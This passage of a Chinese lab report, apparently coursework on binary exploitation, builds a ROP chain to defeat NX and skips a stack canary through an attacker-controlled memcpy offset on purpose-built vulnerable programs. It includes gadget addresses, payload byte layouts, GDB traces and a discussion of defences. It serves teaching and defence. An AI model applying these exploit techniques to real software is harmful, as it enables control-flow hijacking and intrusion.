| `0x30` | `0x401978` | `grade_eval` → 打印目标字符串 |
| `0x38` | `0x401a34` | 裸 `ret`：把 `main` 的入口对齐 |
| `0x40` | `0x4019b4` | `main`：交还控制流，按 EOF 路径正常退出 |

关于最后一格：`grade_eval` 打印完会在 `0x4019b3` 执行 `ret`，此时若不布置后续地址，就会弹到未初始化的栈上而崩溃（见 6.7 的对照）。这里再垫一条 `ret` 后跳回 `main`，程序重新进入主循环：`input()` 再次调用 `gets()`，但标准输入已被 payload 耗尽，`gets()` 返回 `NULL`，于是走 `puts(answer); exit(0)` 的原生分支——进程**正常退出**。

把这条链在栈上的执行过程逐格画出来（每格 8 字节，高地址在上；`←` 标注这一格被哪一步取走）：

```text
                     高地址
  0x…d808   （未写入）
  0x…d800   0x00000000004019b4   main                 ← ⑤ ret 取走，回到 main
  0x…d7f8   0x0000000000401a34   裸 ret               ← ④ grade_eval 的 ret 取走
  0x…d7f0   0x0000000000401978   grade_eval           ← ③ ret 取走，进入 grade_eval
  0x…d7e8   0x0000000000401a34   裸 ret（对齐垫）      ← ② ret 取走
  0x…d7e0   0x0000000000000004   rdi = 4              ← ① pop rdi 取走
  0x…d7d8   0x0000000000401a33   pop rdi ; ret        ← input 的 ret 取走，进入链
  0x…d7d0   0x4242424242424242   Saved RBP（伪）
  0x…d7c8   0x4141414141414141   expression[8..15]
  0x…d7c0   0x4141414141414141   expression[0..7]     ← 缓冲区起点
                     低地址

  $rsp：0x…d7e0 → 0x…d7e8 → 0x…d7f0 → 0x…d7f8 → 0x…d800 → 0x…d808   （逐格上移）
```

对应的逐指令时间线（`%rsp` 均指该条指令执行完毕后的值）：

|  #  |   `%rip`   | 执行的指令                       | 栈操作                        | 执行后 `%rsp` |        `%rsp % 16`        |
| :-: | :--------: | :-------------------------- | :------------------------- | :--------: | :-----------------------: |
|  0  | `0x4018c7` | `ret`（`input` 的尾声）          | 弹出 `0x…d7d8`               | `0x…d7e0`  |             0             |
|  1  | `0x401a33` | `pop rdi`                   | 弹出 `0x…d7e0`，`rdi = 4`     | `0x…d7e8`  |             8             |
|  2  | `0x401a34` | `ret`（gadget 的后半截）          | 弹出 `0x…d7e8`               | `0x…d7f0`  |             0             |
|  3  | `0x401a34` | `ret`（对齐垫）                  | 弹出 `0x…d7f0`               | `0x…d7f8`  | **8** → `grade_eval` 入口 ✔ |
|  4  | `0x401978` | `push rbp` + `sub rsp,0x10` | 写入 `0x…d7f0`（覆盖该槽）         | `0x…d7e0`  |    0 → 调用 `printf` 前 ✔    |
|  5  | `0x4019b2` | `leave`                     | `%rsp ← %rbp`，弹出 `0x…d7f0` | `0x…d7f8`  |             8             |
|  6  | `0x4019b3` | `ret`                       | 弹出 `0x…d7f8`               | `0x…d800`  |             0             |
|  7  | `0x401a34` | `ret`（对齐垫）                  | 弹出 `0x…d800`               | `0x…d808`  |    **8** → `main` 入口 ✔    |

这张图还解释了两个容易忽略的细节：其一，`grade_eval` 的栈帧会**压掉 `0x…d7e0`–`0x…d7f7`**（局部变量区与它自己的 `Saved RBP`），而第 ④ 步要用的 `0x…d7f8` 恰恰是它**自己的返回地址槽**（位于 `%rbp` 之上），不会被局部变量的写入踩坏；其二，每一格被取走后 `%rsp` 才上移 8 字节，所以“链的推进”与“栈指针的推进”是同一件事。

---

### 6.6 GDB 现场：链在栈上，控制流逐格“跳跃”

在 `input` 的 `leave`（`0x4018c6`）下断点，观察栈上已经铺好的链：

![input 的 leave 处：栈上铺好的 ROP 链](images/task6-chain-stack.png)

```text
$rsp = 0x7fffffffd7c0
0x7fffffffd7c0: 0x4141414141414141  0x4141414141414141   <- expression（16 B）
0x7fffffffd7d0: 0x4242424242424242                        <- Saved RBP
0x7fffffffd7d8: 0x0000000000401a33  0x0000000000000004   <- pop rdi / 4
0x7fffffffd7e8: 0x0000000000401a34  0x0000000000401978   <- ret / grade_eval
0x7fffffffd7f8: 0x0000000000401a34                        <- ret（main 在 +0x40 处）
```

可见 payload 与栈帧严丝合缝：16 字节缓冲区、8 字节伪 `Saved RBP`、随后是 6 个 qword 的链。GEF 的 `trace` 面板也把即将到来的“调用者”识别成 `__libc_csu_init`（`0x401a33`）——调试器只认栈上的地址。

单步走完这条链：

![单步走链：进入 grade_eval 时 rdi=4、rsp%16=8](images/task6-chain-travel.png)

```text
=> 0x401978 <grade_eval+0>:  push rbp
[#0] 0x401978 → grade_eval()
gef> p $rdi
$1 = 0x4
gef> p (long)$rsp & 0xf
$2 = 0x8
```

`$rdi = 4` 证明 `pop rdi` gadget 生效，$\text{rsp} \bmod 16 = 8$ 证明 6.4 的对齐推导成立；继续执行即打印目标字符串，最后 `[Inferior 1 (process 4057) exited normally]`。

---

### 6.7 实测结果与对照实验

按 CI 方式运行：

```text
$ python3 ../payload_rop.py | ./dark-calc-nx; echo "exit=$?"
Enter an expression (length up to 15):

 Hope A will be your grade!
Enter an expression (length up to 15):
42_is_The_Ànswer
exit=0
```

![payload_rop.py 成功命中并正常退出](images/task6-success.png)

标准输出中出现了 `Hope A will be your grade!`（前有 `printf` 自带的换行与红色转义），且进程以 `exit 0` 结束——不是“打印完就崩”。

三条链的对照（均实测）：

| 链 | 结果 | 原因 |
| :--- | :--- | :--- |
| `[pop rdi][4][grade_eval]`（3 qword） | 打印一次后 **SIGSEGV** | `grade_eval` 入口 $\text{rsp} \equiv 0$；且其 `ret` 弹到未初始化栈 |
| `[pop rdi][4][ret][grade_eval]`（4 qword） | 打印一次后 **SIGSEGV** | 对齐已修正，但 `grade_eval` 的 `ret` 仍弹到未初始化栈 |
| **`[pop rdi][4][ret][grade_eval][ret][main]`（6 qword）** | **打印 + `exit 0`** | 对齐与收尾都正确 |

有个值得记录的细节：本机 glibc 对 `grade_eval` 入口未对齐的情况**并不报错**（第一条链同样打印成功），崩溃只发生在返回时。也就是说，**“能打印”不等于“对齐正确”**——换一个 glibc 版本或换一条调用路径（例如内部用到对齐敏感的 SSE 指令），未对齐就可能变成 `printf` 内部的 `SIGSEGV`。实验提示第 3 点提醒的正是这件事，因此我们仍然按 ABI 严格补了那条 `ret`。

---

### 6.8 讨论：为什么 NX 挡不住 ROP，各层防御又如何补位

#### （1）为什么不用经典的 ret2csu？

`__libc_csu_init` 里确实存在更强的组合：`0x401a10` 的

```text
mov rdx, r15 ; mov rsi, r14 ; mov edi, r13d ; call QWORD PTR [r12+rbx*8]
```

可以一次控制三个参数并调用**任意函数指针**。但它要求内存中存在一个“指向 `grade_eval` 的 8 字节指针”，供 `[r12+rbx*8]` 读取。而 `dark-calc-nx` 唯一会写入的固定缓冲区是 `.bss` 里的 `command_buf`（`0x602090`），`input()` 又是用 `strcpy` 把数据写进去的——`strcpy` 遇到第一个 `0x00` 就停止，而地址 `0x0000000000401978` 的高 5 字节全是 0，根本写不进去；栈地址又被 ASLR 随机化，无法硬编码。因此 ret2csu 在本任务里“用不上”，最短路径反而是那个错位的 `pop rdi ; ret`。

#### （2）为什么 payload 里一个栈地址都没有？

72 字节里只有 `A`、`B`、`4` 与 `.text` 段的绝对地址，链本身通过 `%rsp` 相对寻址。因此即使 `[stack]` 每次运行都落在不同地址（截图中的 `0x7ffffff…` 只是 GDB 关闭 ASLR 后的取值），payload 依然有效——这正是 ROP 能绕过 ASLR 的原因：**它只需要代码地址固定，不需要栈地址可预测**。

#### （3）实验：`src/aslr.c` 说明了“随机化”的边界

实验仓库里的 `src/aslr.c` 只有 7 行，做的事情非常朴素——把栈上局部变量的地址打印出来：

```c
#include <stdio.h>

int main() {
  int i = 42;         // 局部变量位于栈上
  printf("%p\n", &i); // 打印它的地址
  return 0;
}
```

编译后连续运行 5 次，再在关闭 ASLR 的模式下运行 3 次：

```text
$ cc -O0 -o aslr src/aslr.c && for i in 1 2 3 4 5; do ./aslr; done
0x7ffe7cccade4
0x7ffe67135384
0x7ffe743e9094
0x7ffee56087c4
0x7ffe4d269d84

$ setarch x86_64 -R ./aslr        # 关闭 ASLR
0x7fffffffe094
0x7fffffffe094
0x7fffffffe094
```

这个实验把“ASLR 随机了什么”说得很清楚：

- 同一程序、同一输入，**栈基址每次运行都不同**（前 5 行的高位字节在变），因此“栈上数据/代码的绝对地址”不可预测——任务五那种把 `0x721000800fd0` 写死的做法在开启 ASLR 的普通程序上会立刻失效。
- 一旦关闭 ASLR，三次运行**地址完全相同**，说明变化确实来自随机化，而不是编译器或链接器。
- 但注意：`aslr.c` 里变的是**栈地址**；对 **non-PIE** 的 `dark-calc-nx` 来说，**代码段地址始终是 `0x400000` 起**，gadget 的地址一个都没变。因此 **ASLR 单独无法阻止 6.5 的链**——这正是“PIE 与 ASLR 必须配合”的原因。

#### （4）NX 为什么挡不住 ROP？

NX/DEP 是**页级权限**：页表里的 X 位回答的是“这一页能不能被取指”，而不是“取出来的指令是否按原顺序执行”。ROP 的每一条指令都来自 `.text`（`r-x` 页），CPU 取指时完全合法，被改写的只是**控制流的顺序**，没有任何一次“执行数据”的操作。用两个任务的对比最能说明问题：

| | 任务五：栈空间执行 | 任务六：ROP |
| :--- | :--- | :--- |
| 依赖的内存权限 | 栈页必须**可执行**（`rwx`） | 只需栈**可写**（`rw-`）+ 代码页可执行（本来就有的 `r-x`） |
| `%rip` 的落点 | 栈上的 `0x721000800fd0` | `.text` 中的 `0x401a33`、`0x401978` 等 |
| NX 的作用 | **直接阻断**（取指即触发保护异常） | **无效**（每条指令都在合法代码页内） |

换句话说，NX 禁止的是“自带新武器入境”，而 ROP 用的是“机场里本来就有的工具”。

#### （5）PIE / ASLR / Canary / CFI 分别克制 ROP 的哪一环

| 机制 | 作用的环节 | 对 6.5 这条链是否有效 | 说明 |
| :--- | :--- | :---: | :--- |
| NX / DEP | 页级取指权限 | ✘ | 链上指令都在 `r-x` 段 |
| 栈 ASLR | 栈基址随机化 | ✘ | payload 不含栈地址；但能挡住 ret2stack、`jmp rsp` 一类 |
| **PIE + ASLR** | **代码基址随机化** | ✔ | gadget 地址变成未知数；本实验二进制是 non-PIE 才给了固定地址 |
| **Stack Canary** | 返回地址前的哨兵值 | ✔ | 溢出写返回地址前必先改 canary，函数返回前校验失败 → `__stack_chk_fail`；绕过需泄露或逐字节爆破（任务七） |
| CFI：CET-IBT | 间接 `call`/`jmp` 的目标必须是 `endbr64` | △ | 本链全部用 `ret` 推进，IBT 管不到；它主要压制 JOP/COP |
| **CFI：CET-SHSTK** | 每次 `ret` 与影子栈中的返回地址比对 | ✔ | 最对症：本链的每一次 `ret` 都会与影子栈失配 → `#CP` 异常 |
| RELRO | GOT 只读 | — | 与本链无关（本链不写 GOT） |

几点展开：

1. **PIE 为什么是“对症药”**：ROP 的能量完全来自“gadget 地址已知”。把主程序也编译成 PIE，再配合 ASLR，`0x401a33` 每次运行都会落在不同的基址上，攻击者必须先泄露一个代码地址才能算偏移——这一步就把“一次溢出直接拿 shell”抬高成了“溢出 + 信息泄露”两步。
2. **Canary 只保护“返回地址”这一条路**：它把哨兵放在缓冲区与 `Saved RBP`/返回地址之间，函数返回前检查哨兵是否被改写。它的局限也很明显：只覆盖返回地址（不覆盖函数指针、GOT 等），且可以被泄露绕过——这正是任务七要演示的内容。
3. **CET 要分清 IBT 与 SHSTK**：IBT 要求所有**间接跳转**的目标以 `endbr64` 开头，这会让“跳到指令中间”的 JOP 类攻击失效；但经典 ROP 用的是 `ret`，`ret` 由 **SHSTK（影子栈）** 保护——每次返回都与一份受保护的副本比对。对本任务这种“纯 `ret` 链”，SHSTK 是致命一击，而 IBT 单独并不够。代价是需要 CPU/内核/编译器的共同支持（`-fcf-protection=full`）。
4. **纵深防御**：单独任何一层都有缺口（NX 挡不住复用、ASLR 挡不住信息泄露、Canary 挡不住函数指针、IBT 挡不住 `ret`）。现代系统的做法是**同时打开**——Non-PIE 关掉、Canary 打开、全量 PIE + ASLR、CET 硬件支持，再叠加 CFI 与代码审计，才把利用成本抬到足够高。这就是实验开头所说的“猫鼠游戏”。

---

### 6.9 小结

- ROP 把“注入指令”变成了“**在固定代码段里挑选指令碎片**”，只需地址可预测即可工作；本任务用一条错位解码出的 `pop rdi ; ret` 加一次函数跳转就完成了目标。
- 栈对齐是一条**模 16 的算术约束**（$\text{rsp}_n = \text{rbp} + 8(n+1)$），`ret` 既能当“跳板”也能当“对齐补丁”，这已经是本实验第三次用到同一规则。
- 实测的三种链说明：**“能跳过去”只是第一步，能否对齐、能否安全返回，才是 exploit 是否“干净”的分水岭**。
- 防御层面，NX 只封堵“执行数据”，真正让 ROP 难受的是**代码地址随机化**（PIE + ASLR）与**返回地址完整性**（Canary、CET 影子栈）；`src/aslr.c` 的实验则说明：随机化只对“依赖该地址的利用”有效——本任务的链恰好不依赖任何栈地址，所以 PIE 才是它的克星。

---

## 任务七：Canary（10 pts 测试 + 10 pts 报告）

### 7.1 靶子与保护：第一次遇到“溢出会被检测”的程序

`dark-log` 的源码比前两个靶子更“现代”一些：它用 `gets()` 读入，但把数据复制进结构体时用的是**由成员 `len` 控制目的地址**的 `memcpy`：

```c
struct log_frame {
  char expression[128];
  char logMsg[128];
  int len;
  char pad[8];
};

void input(void) {
  struct log_frame f;
  f.len = 0;
  puts("Enter a log message:");
  if (gets(f.expression) == NULL) return;
  memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));
  return;
}
```

`checksec` 显示它开启了 Stack Protector：

![dark-log 的 checksec：Canary 已开启](images/task7-check.png)

```text
Canary   : ✔        NX    : ✔        PIE   : ✘
Fortify  : ✘        RELRO : Partial
```

与前两个任务最本质的区别在于：**这一次，把返回地址直接覆盖掉的做法会在 `ret` 之前被检测出来**。本任务因此从“如何写坏返回地址”变成了“如何在不触碰哨兵的前提下写坏返回地址”。

---

### 7.2 栈帧与结构体布局：从汇编推出每一个偏移

`disassemble input` 给出了完整的布局证据：

![disassemble input](images/task7-dsa-input.png)

```text
0x4016da  sub  rsp,0x120             ; 整个结构体 + Canary 的栈空间
0x4016e1  mov  rax,QWORD PTR fs:0x28 ; 取出 Canary
0x4016ea  mov  QWORD PTR [rbp-0x8],rax
0x4016f0  mov  DWORD PTR [rbp-0x20],0 ; f.len = 0
0x401701  lea  rax,[rbp-0x120]        ; &f.expression
0x40170b  call gets@plt
0x401719  mov  eax,DWORD PTR [rbp-0x20] ; 读 f.len（可被溢出改写！）
0x40171e  lea  rdx,[rbp-0x120]
0x401725  sub  rdx,0xffffffffffffff80    ; rdx = &f.logMsg = rbp-0xa0
...
0x4017df  mov  rax,QWORD PTR [rbp-0x8]   ; Canary 校验
0x4017e3  xor  rax,QWORD PTR fs:0x28
0x4017ec  je   0x4017f3
0x4017ee  call __stack_chk_fail@plt
0x4017f3  leave
0x4017f4  ret
```

以 `f.expression[0]`（即 `rbp-0x120`）为原点，可以列出**每一个成员与两个控制信息**的精确坐标：

| 偏移（相对 `rbp`） | 字段 | 字节数 | 依据 |
| :---: | :--- | :---: | :--- |
| `-0x120` | `f.expression[0]` | 128 | `0x401701: lea rax,[rbp-0x120]` → `gets` |
| `-0x0a0` | `f.logMsg[0]` | 128 | `0x40171e`–`0x401729`：`rbp-0x120 + 0x80` |
| `-0x020` | `f.len` | 4 | `0x4016f0: mov DWORD [rbp-0x20],0`；`0x401719` 再次读出 |
| `-0x01c` | `f.pad[0]` | 8 | 源码成员顺序；编译器未重排 |
| **`-0x008`** | **Canary** | 8 | `0x4016ea: mov [rbp-0x8],rax`（`fs:0x28`） |
| `+0x000` | `Saved RBP` | 8 | — |
| `+0x008` | `input` 的返回地址 | 8 | — |

> 一个容易忽略的事实：**`f.len` 位于 Canary 的低地址侧**。这意味着任何“一路向高地址写”的连续溢出，**必然先改写 `len`，才可能碰到 Canary**——这一点在 7.3 的对照实验里会引发一个很有意思的现象。

（`f.pad` 结束于 `rbp-0x14`，其后还有 12 字节的对齐填充，才轮到 `rbp-0x8` 的 Canary；这段填充同样是“安全余量”的一部分。）

`dark-log` 的 `grade_eval` 同样带 Canary（`0x40168b` 存、`0x4016c0`–`0x4016cf` 校验），说明 Canary 是**逐函数**部署的：

![disassemble grade_eval](images/task7-dsa-grade-eval.png)

再由 `main` 的序言推出它与 `input` 帧的关系：`main` 先 `push rbp`（`rbp_main`）、`sub rsp,0x10`，随后 `call input` 压入 8 字节返回地址，`input` 再 `push rbp`，于是

$$\text{rbp}_{\text{input}} = \text{rbp}_{\text{main}} - 0x20$$

代回上表即可得到 `main` 一侧的坐标：

| 相对 `input` 的 `rbp` | 内容 |
| :---: | :--- |
| `+0x018` | **`main` 的 Canary**（`rbp_main-0x8`） |
| `+0x020` | `main` 的 `Saved RBP` |
| **`+0x028`** | **`main` 的返回地址**（指向 `__libc_start_call_main`，即 `main` 返回至 libc 之处） |

---

### 7.3 对照实验：常规溢出确实失效了

#### （1）边界实验：280 与 281 字节，只差 1 个字节

如果只是“发一段足够长的 `'A'`”，程序根本走不到 Canary 检查——因为 `len` 会先被写成 `0x41414141`，随后的 `memcpy` 立刻以野指针崩溃（实测 `exit 139`，崩在 `0x40173a` 的 `mov [rax],rdx`）。**要让 Canary 成为“唯一的罪魁祸首”，必须先把 `len` 清零**，构造两个只差 1 字节的输入：

```bash
# 280 字节：256 个 A + len=0 + 20 个 A，正好停在 Canary 之前
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*256 + b"\x00"*4 + b"A"*20)' > /tmp/c_280.bin
# 281 字节：再多 1 个 A，压到 Canary
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*256 + b"\x00"*4 + b"A"*21)' > /tmp/c_281.bin
```

![280 与 281 字节的对照：前者正常退出，后者触发 stack smashing detected](images/task7-canary-works.png)

```text
$ ./dark-log < /tmp/c_280.bin; echo "exit=$?"
Enter a log message:
Log saved.
exit=0

$ ./dark-log < /tmp/c_281.bin; echo "exit=$?" 2>&1
Enter a log message:
*** stack smashing detected ***: terminated
Aborted
exit=134
```

`134 = 128 + 6`，即 **SIGABRT**。这个“差 1 字节”的边界并非巧合：

- `gets()` 会在输入末尾补一个 `'\0'`。输入 280 字节时，这个 `\0` 落在相对 `f.expression[0]` 的偏移 `0x118`（即 `rbp-0x8`），**Canary 的最低字节**；
- 而 x86-64 的 Canary **最低字节按设计就是 `0x00`**（这样 `strcpy`/`gets` 之类的字符串函数无法把它整体泄露出去）；
- 于是“写了一个 0 到本来就是 0 的位置”，校验通过；第 281 个字节把该位置改成 `0x41`，校验必然失败。

#### （2）在 GDB 里看“校验失败”的那一瞬间

在 `0x4017df`（校验的第一条指令）下断点，用 281 字节输入运行：

![Canary 被改写：栈上的值与 fs:0x28 不一致](images/task7-canary-mismatch.png)

```text
0x4017df <input+0x109>  mov rax, QWORD PTR [rbp-0x8]
0x4017e3 <input+0x10d>  xor rax, QWORD PTR fs:0x28
0x4017ec <input+0x116>  je  0x4017f3

gef> x/gx $rbp-0x8
0x…d7c8: 0xc922a725b4370041      ← 栈上保存的 Canary（已被改写）
gef> p/x *(unsigned long*)($fs_base+0x28)
$1 = 0xc922a725b437d500          ← 寄存器里的真实 Canary
```

对比两组字节（小端序）可以发现：真实值是 `00 d5 37 b4 25 a7 22 c9`，栈上变成了 `41 00 37 b4 25 a7 22 c9`——**第 281 个字节把 byte0 从 `0x00` 改成 `0x41`，`gets` 的终止符又把 byte1 改成了 `0x00`**，其余 6 字节完全相同。`je` 于是不跳转，控制流落到 `call __stack_chk_fail`：

![停在 call __stack_chk_fail，调用栈回到 main](images/task7-canary-abort.png)

```text
0x4017ee <input+0x118>  call 0x401550 <__stack_chk_fail@plt>
gef> bt
#0  0x00000000004017ee in input ()
#1  0x0000000000401811 in main ()
```

进程随后被 `abort()` 终止（`SIGABRT`）。**结论：只要写入越过 `0x118`，返回地址就永远不会被用到**——常规溢出路线被彻底封死。

---

### 7.4 绕过设计：把 128 字节的写入整体搬到 Canary 之上

Canary 检查的是“函数返回前，`[rbp-0x8]` 是否仍等于 `fs:0x28`”。它并不检查“有没有人写了别的内存”。而 `input()` 恰好在检查之前执行了一次**目的地址可被我们控制**的 `memcpy`：

$$\text{dest} = \text{\&}f.logMsg + f.len = (\text{rbp} - 0xa0) + f.len,\qquad \text{长度恒为 } 128$$

`f.len` 是结构体的普通成员，可以被溢出改写；`gets()` 的目标是 `f.expression`，从 `rbp-0x120` 起向高地址写，相对 `f.expression[0]` 的偏移 `0x100` 处正是 `f.len`。于是只要让输入长到 `0x104` 字节，就能**显式地设定 `len`**，而完全不碰到偏移 `0x118` 的 Canary：

$$\text{令 } len = 0xc8 \;\Rightarrow\; \text{dest} = (\text{rbp}-0xa0)+0xc8 = \text{rbp}+0x28$$

`rbp+0x28` 正是由 7.2 推出的 **`main` 的返回地址**。这一次 128 字节的写入从 `rbp+0x28` 一直覆盖到 `rbp+0xa7`，而：

- `input` 的 Canary 在 `rbp-0x8`，`main` 的 Canary 在 `rbp+0x18`，**都在这块区域的下方**，一个字节都不会被碰到；
- `main` 的 `Saved RBP` 在 `rbp+0x20`，同样安然无恙。

换句话说：**我们并没有“猜中”或“泄露”Canary，而是让这次越界写从 Canary 的头顶飞了过去。**

两层栈帧的纵向结构与“凌空跳过”路径如下所示（高地址在上）：

```text
                       高地址
  rbp+0xa7  ┌───────────────────────────────────────┐
     ⋮      │  memcpy 写入尾段（96 B 填充）           │ ◀── 写入范围：[rbp+0x28, rbp+0xa7]
  rbp+0x28  │  main 的返回地址 ← ROP 链（4 qword）   │ ◀──┐    （总长 128 B）
  rbp+0x20  │  main 的 Saved RBP（未触碰）           │    │
  rbp+0x18  │  ★ main 的 Canary（未触碰，安全！）     │    │  memcpy(logMsg + 0xc8,
  rbp+0x08  │  input 的返回地址 0x401811（未触碰）    │    │         expression, 128)
  rbp+0x00  │  input 的 Saved RBP（未触碰）          │    │  从两层 Canary 头顶飞越！
  rbp-0x08  │  ★ input 的 Canary（未触碰，安全！）    │    │
  rbp-0x1c  │  f.pad[8] + 对齐填充（仅落 1B '\0'）   │    │
  rbp-0x20  │  f.len = 0x000000c8 (200)  ───────────┼────┘
  rbp-0xa0  │  f.logMsg[128]（填充）                 │ ◀── gets 写入止步于 rbp-0x1c，
  rbp-0x120 │  f.expression[128]（含 ROP 链源数据）  │     完全不触及 rbp-0x8 的 Canary
            └───────────────────────────────────────┘
                       低地址
```

payload 共 260 字节：

$$\text{payload} = \underbrace{128}_{\text{链}+\text{填充}} + \underbrace{128}_{\text{logMsg 区填充}} + \underbrace{4}_{len = 0xc8}$$

| 偏移 | 内容 | 作用 |
| :---: | :--- | :--- |
| `0x00`–`0x1f` | `a3 18 40 00…`、`04 00…`、`a4 18 40 00…`、`77 16 40 00…` | 4 个 qword 的 ROP 链（被整块拷到 `rbp+0x28`） |
| `0x20`–`0x7f` | `90` × 96 | 填充 |
| `0x80`–`0xff` | `90` × 128 | `logMsg` 区填充（不会被读取） |
| **`0x100`–`0x103`** | **`c8 00 00 00`** | **`f.len = 0xc8`** |
| `0x104` 起 | `gets` 补写的 `\0` | 落在 `f.pad`，无影响；**未触及 `0x118` 的 Canary** |

---

### 7.5 ROP 链与栈对齐

链本身与任务六同构，地址全部来自 `dark-log` 自己的 `.text`（非 PIE，基址固定）：

| 地址 | 字节 | 指令 | 来源 |
| :---: | :---: | :--- | :--- |
| `0x4018a3` | `5f c3` | `pop rdi ; ret` | `__libc_csu_init` 中 `41 5f` 的错位解码 |
| `0x4018a4` | `c3` | `ret` | 同上，用于对齐 |
| `0x401677` | — | `grade_eval` 入口 | 目标函数 |

对齐仍然由模 16 的约束决定。`main` 的返回地址被弹出后 $\text{rsp} = \text{rbp}+0x30$，而 $\text{rbp} \equiv 0 \pmod{16}$：

| 已弹出 qword 数 $n$ | 位置 | $\text{rsp}_n$ | $\text{rsp}_n \bmod 16$ | 是否合格 |
| :---: | :--- | :---: | :---: | :---: |
| 1 | `pop rdi` | $\text{rbp}+0x30$ | 0 | — |
| 2 | `4` | $\text{rbp}+0x38$ | 8 | — |
| 3 | 直接放 `grade_eval` | $\text{rbp}+0x40$ | **0** | ✘ 差 8 |
| 4 | 先过一条 `ret` 再进 `grade_eval` | $\text{rbp}+0x48$ | **8** | ✔ |

所以链写成 `[pop rdi][4][ret][grade_eval]`，与任务六的结论一致——这已经是本实验**第四次**用到同一条 ABI 规则。

---

### 7.6 GDB 现场：`len` 生效、Canary 完好、返回地址被改写

在 `gets()` 返回后（`0x401710`）观察，`f.len` 已经变成 200（`0xc8`），Canary 仍是原值：

![gets 返回后：f.len = 0xc8，Canary 未动](images/task7-flen200.png)

```text
0x401710 <input+0x3a>  test rax,rax
gef> p/d *(int*)($rbp-0x20)
$1 = 200                                  ← f.len = 0xc8
gef> x/gx $rbp-0x8
0x…d7c8: 0x7c014a1239b31500               ← Canary（低字节 0x00）
gef> p/x $rbp-0xa0 + *(int*)($rbp-0x20)
$2 = 0x7fffffffd7f8                       ← 即 rbp+0x28，main 的返回地址
```

`memcpy` 执行完、走到 Canary 校验处（`0x4017df`）时：

![memcpy 之后：main 的返回地址已被改写，Canary 仍是原值](images/task7-memcpy-main.png)

```text
gef> x/gx $rbp+0x28
0x…d7f8: 0x00000000004018a3               ← main 的返回地址 = pop rdi ; ret
gef> x/gx $rbp-0x8
0x…d7c8: 0xc3fb5b6554b8b100               ← Canary 原封不动（低字节 0x00）
```

两图对照可见：返回地址已被改写为目标 gadget，而 Canary 槽位在 `memcpy` 执行前后安然无恙（注：两张截图取自两次独立运行，每次进程启动内核都会通过 `AT_RANDOM` 重新生成随机 Canary，这顺带验证了 Canary 的运行期随机性；在同一次运行中，`[rbp-0x8]` 与 `fs:0x28` 逐比特完全一致）。因此 `0x4017ec` 的 `je` 被正常跳转，`input` 安然返回到 `main`；`main` 打印 `Log saved.` 并通过它自己的 Canary 校验后，在 `0x401834` 的 `leave; ret` 处把控制流交给链——**劫持发生在 `main` 正常返回的那一刻**。

---

### 7.7 实测结果

```text
$ python3 ../payload_canary.py | ./dark-log; echo "exit=$?"
Enter a log message:
Log saved.

 Hope A will be your grade!
Segmentation fault
exit=139
```

![payload_canary.py 成功命中目标字符串](images/task7-success.png)

- `Enter a log message:` → `Log saved.` 是 `main` 的**原生输出**，说明 `input`、`main` 两层的 Canary 校验全部通过；
- `Hope A will be your grade!` 由 `grade_eval(4)` 打印（`printf` 自带换行与红色转义）；
- 最后的 `SIGSEGV` 发生在 `grade_eval` 的 `ret`（`0x4016d5`）：链只有 4 个 qword，`grade_eval` 返回时会弹出我们填充的 `0x9090…`，落到非规范地址。`dark-log` 没有 `exit@plt`，因此无法像任务六那样“优雅收尾”：

![grade_eval 的 ret 落到填充字节，触发 SIGSEGV](images/task7-SIGSEGV.png)

这并不影响任务判定：`grade_eval` 内部已经 `fflush(stdout)`，目标字符串在崩溃前已写入标准输出。

---

### 7.8 讨论

#### （1）为什么 Canary 没有拦住这次攻击？

Canary 是一道**完整性检查**，而不是访问控制：它只回答“函数返回时，哨兵还是不是原来的哨兵”，并不回答“有没有人写过其他内存”。本方案抓住了两个事实的乘积：

1. `memcpy` 的**目的地址**是 `logMsg + len`，而 `len` 在 `expression` 的高地址方向、**低于** Canary，可被 `gets` 直接改写；
2. `memcpy` 的**长度**是编译期常量 128——它从 `rbp+0x28` 起向高地址写，既足以覆盖 `main` 的返回地址，又**不会向下够到** `rbp+0x18` 的 Canary。

于是攻击者不需要与 Canary 正面冲突，只需要把它“绕过去”。这类思路在真实漏洞中很常见：一旦程序里有“可被数据驱动的指针/偏移 + 一次定长写”，Canary 就形同虚设。

#### （2）变量重排为什么能让这招失效？（题目要求的思考题）

关键在于：**本攻击成立的根因不是 Canary 本身弱，而是 `len` 与“越界写方向”之间的相对位置**。把局部变量的存储顺序重新排列，就能破坏这个前提：

1. **把被 `gets` 写入的数组放到结构体的最后一个成员（最高地址）**，让它与 Canary 直接相邻。此时溢出会**立刻踩到 Canary**，而不是先踩到 `len`；`len` 位于低地址，完全不受影响，`memcpy` 的目的地址重新变成常量 `logMsg`。
2. **把 `len` 放到结构体最前面**（最低地址），与缓冲区之间隔开。即使缓冲区溢出，也碰不到 `len`，可变的偏移就不存在了。
3. **不要让 `memcpy` 的长度和目的地址同时来自“可被输入影响的数据”**：例如在复制前检查 `len + sizeof(expression) <= sizeof(logMsg)`（按当前结构，这等价于强制 `len == 0`），或干脆把 `len` 改成不可变的常量。

这正是 GCC 的 `-fstack-protector-strong` 所做的事之一：它会**重新排列栈上局部变量，把数组紧贴着 Canary 放置**，让任何数组溢出都优先触发哨兵。值得一提的是，`dark-log` 之所以开启了 Stack Protector 却没能把 `expression` 重排到 `len` 之后，正是因为作者将二者打包进了同一个 `struct log_frame` 结构体——**C 语言标准严格禁止编译器改变结构体成员的声明顺序**，从而强行锁死了 `len` 位于缓冲区高地址侧的危险布局。换言之，Canary 的强度不仅取决于“有没有放”，还取决于“放在哪里、周围是什么”——**数据布局本身就是安全机制的一部分**。

#### （3）Canary 可以被怎样绕过？本实验只演示了其中一种

| 绕过思路 | 原理 | 本实验是否可行 |
| :--- | :--- | :--- |
| **跳过（skip）** | 用可控偏移把写入搬到哨兵之上 | ✔ 本方案（`len = 0xc8`） |
| **泄露（leak）** | 先读出 Canary，再在 payload 中原样写回 | 需要格式化字符串/越界读等第二个漏洞 |
| **逐字节爆破（brute force）** | `fork` 型服务中 Canary 不变，逐字节猜（最低字节已知为 0） | 单次进程模型下不可行 |
| 改写函数指针/`longjmp` 等 | 不经过返回地址 | 本程序没有可利用的这类数据 |

#### （4）防御视角

1. **根因修复**：把 `gets()` 换成 `fgets(buf, sizeof buf, stdin)`；把 `memcpy` 的可变目的偏移 `f.len` 改为常量或施加严格边界检查（确保 `f.len >= 0 && f.len + sizeof(f.expression) <= sizeof(f.logMsg)`）；编译时开启 `-D_FORTIFY_SOURCE=2`。
